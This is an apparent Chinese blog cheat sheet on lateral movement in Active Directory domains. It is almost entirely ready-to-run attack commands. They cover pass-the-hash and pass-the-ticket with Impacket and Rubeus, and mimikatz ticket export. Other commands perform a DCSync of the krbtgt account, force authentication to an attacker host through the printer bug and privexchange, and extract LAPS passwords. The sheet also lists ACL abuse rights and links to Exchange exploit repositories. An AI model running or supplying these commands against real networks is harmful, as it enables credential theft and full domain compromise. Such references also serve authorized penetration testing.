---
title: "域渗透 05：横向移动与委派利用"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "介绍域内横向移动与委派利用，包括 PTH/PTK、非约束/约束/基于资源的约束委派、dcsync、打印机 SpoolService 漏洞、ACL 攻击、LAPS、privexchange 与 IPC 等。"
cover: assets/covers/10.webp
draft: false
---

## 横向移动

### PTH

```
psexec.py -hashes ":<hash>" <user>@<ip>

wmiexec.py -hashes ":<hash>" <user>@<ip>

atexec.py -hashes ":<hash>" <user>@<ip> "command"

evil-winrm -i <ip>/<domain> -u <user> -H <hash>

xfreerdp /u:<user> /d:<domain> /pth:<hash> /v:<ip>
```

### PTK

```
python getTGT.py <domain>/<user> -hashes :<hashes>
export KRB5CCNAME=/root/impacket-examples/domain_ticket.ccache
python psexec.py <domain>/<user>@<ip> -k -no-pass

Rubeus asktgt /user:victim /rc4:<rc4value>
Rubeus ptt /ticket:<ticket>
Rubeus createnetonly /program:C:\Windows\System32\[cmd.exe||upnpcont.exe]
Rubeus ptt /luid:0xdeadbeef /ticket:<ticket>
```

### 非约束委派

#### 获取票据

```
privilege::debug sekurlsa::tickets /export sekurlsa::tickets /export

Rubeus dump /service:krbtgt /nowrap

Rubeus dump /luid:0xdeadbeef /nowrap
```

#### 查找非约束委派主机

```
Get-NetComputer -Unconstrained

Get-DomainComputer -Unconstrained -Properties DnsHostName

MATCH (c:Computer {unconstraineddelegation:true}) RETURN c

MATCH (u:User {owned:true}), (c:Computer {unconstraineddelegation:true}), p=shortestPath((u)-[*1..]->(c)) RETURN p
```

### 约束委派

#### 获取票据

```
privilege::debug sekurlsa::tickets /export sekurlsa::tickets /

Rubeus dump /service:krbtgt /nowrap

Rubeus dump /luid:0xdeadbeef /nowrap
```

#### 查找约束委派主机

```
Get-DomainComputer -TrustedToAuth -Properties DnsHostName, MSDS-AllowedToDelegateTo

MATCH (c:Computer), (t:Computer), p=((c)-[:AllowedToDelegate]->(t)) RETURN p

MATCH (u:User {owned:true}), (c:Computer {name: "<MYTARGET.FQDN>"}), p=shortestPath((u)-[*1..]->(c)) RETURN p
```

### 基于资源的约束委派

### dcsync

```
lsadump::dcsync /domain:htb.local /user:krbtgt # Administrators, Domain Admins, Enterprise Admins  组下的账户都行
```

### 打印机 SpoolService 漏洞利用

```
rpcdump.py <domain>/<user>:<password>@<domain_server> | grep MS-RPRN
printerbug.py '<domain>/<username>:<password>'@<Printer IP> <RESPONDERIP>
```

### AD域ACL攻击(aclpwn.py)

```
GenericAll on User
GenericAll on Group
GenericAll / GenericWrite / Write on Computer
WriteProperty on Group
Self (Self-Membership) on Group
WriteProperty (Self-Membership)
ForceChangePassword
WriteOwner on Group
GenericWrite on User
WriteDACL + WriteOwner
```

### 获取LAPS管理员密码

```
Get-LAPSPasswords -DomainController <ip_dc> -Credential <domain>\<login> | Format-Table -AutoSize

foreach ($objResult in $colResults){$objComputer = $objResult.Properties; $objComputer.name|where {$objcomputer.name -ne $env:computername}|%{foreach-object {Get-AdmPwdPassword -ComputerName $_}}}
```

### privexchange漏洞

```
python privexchange.py -ah <attacker_host_or_ip> <exchange_host> -u <user> -d <domain> -p <password>

ntlmrelayx.py -t ldap://<dc_fqdn>--escalate-user <user>
```

#### Exchange的利用

- [**Exchange2domain**](https://github.com/Ridter/Exchange2domain)
- [**CVE-2018-8581**](https://github.com/WyAtu/CVE-2018-8581/)
- [**CVE-2019-1040**](https://github.com/Ridter/CVE-2019-1040)
- [**CVE-2020-0688**](https://github.com/Ridter/CVE-2020-0688)
- [**NtlmRelayToEWS**](https://github.com/Arno0x/NtlmRelayToEWS)
- [**ewsManage**](https://github.com/3gstudent/ewsManage)
- [**CVE-2021-26855**](https://github.com/h4x0r-dz/CVE-2021-26855)
- [**CVE-2021-28482**](https://gist.github.com/testanull/9ebbd6830f7a501e35e67f2fcaa57bda)

### IPC

```
net use \\ip\ipc$ "password" /user:"administrator"
net use \\ip\c$ "password" /user:"administrator"


```

### 其他横移

```
1.向WSUS服务器数据库注入恶意程序更新		WSUSpendu.ps1 # 需要先拿下 WSUS 更新分发服务器

2.MSSQL Trusted Links			use exploit/windows/mssql/mssql_linkcrawler

3.GPO Delegation

4.ADCS
```